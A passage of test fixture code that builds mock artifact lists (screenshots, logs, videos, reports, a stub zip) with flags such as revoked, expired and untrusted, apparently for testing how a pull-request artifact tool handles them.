        createdAt: "2026-12-20T10:00:00.000Z",
        flags: { superseded: true },
      }),
      artifact("corrupted-notes.md", "text/markdown", text("# Notes, altered in transit\n"), { purpose: "input", sha256: "f".repeat(64) }),
      artifact("lane.jpg", "image/jpeg", MOCKUP_PNG, { purpose: "input" }),
      artifact("old-mockup.png", "image/png", MOCKUP_PNG, { purpose: "input", flags: { revoked: true } }),
      artifact("expired-trace.log", "text/plain", BUILD_LOG, { purpose: "evidence", expiresAt: "2026-12-01T00:00:00.000Z", flags: { expired: true } }),
      artifact("edited-review.md", "text/markdown", text("# Review\n"), { purpose: "review", flags: { trusted: false, untrustedReason: "edited" } }),
    ],
    pull: [
      artifact("overview-dark.png", "image/png", SCREENSHOT_PNG, { target: "pull", number: 57, commit: head }),
      artifact("raw-captures.zip", "application/zip", new Uint8Array([0x50, 0x4b, 5, 6, ...new Array(18).fill(0)]), {
        target: "pull",
        number: 57,
        commit: head,
      }),
      artifact("vitest-junit.json", "application/json", JUNIT_JSON, { target: "pull", number: 57, commit: head }),
      artifact("build.log", "text/plain", BUILD_LOG, { target: "pull", number: 57, commit: head }),
      artifact("studio-visual-001.md", "text/markdown", REPORT_MD, { target: "pull", number: 57, purpose: "output", commit: head }),
      artifact("tour.webm", "video/webm", RECORDING_WEBM, { target: "pull", number: 57, commit: head }),
      artifact("full-walkthrough.webm", "video/webm", largeRecording(), { target: "pull", number: 57, commit: head }),
      artifact("release-notes.pdf", "application/pdf", RELEASE_PDF, { target: "pull", number: 57, purpose: "output", commit: head }),
      artifact("full-trace.json", "application/json", null, { target: "pull", number: 57, size: 48 * 1024 * 1024, visibility: "writers", commit: head }),
    ],
    unmanaged: [
      {
        url: "https://github.com/user-attachments/assets/00000000-0000-4000-8000-000000000001",
        kind: "asset",
        name: "whiteboard-photo.png",
        source: "description",
        author: "a-person",
      },
    ],
  };
}
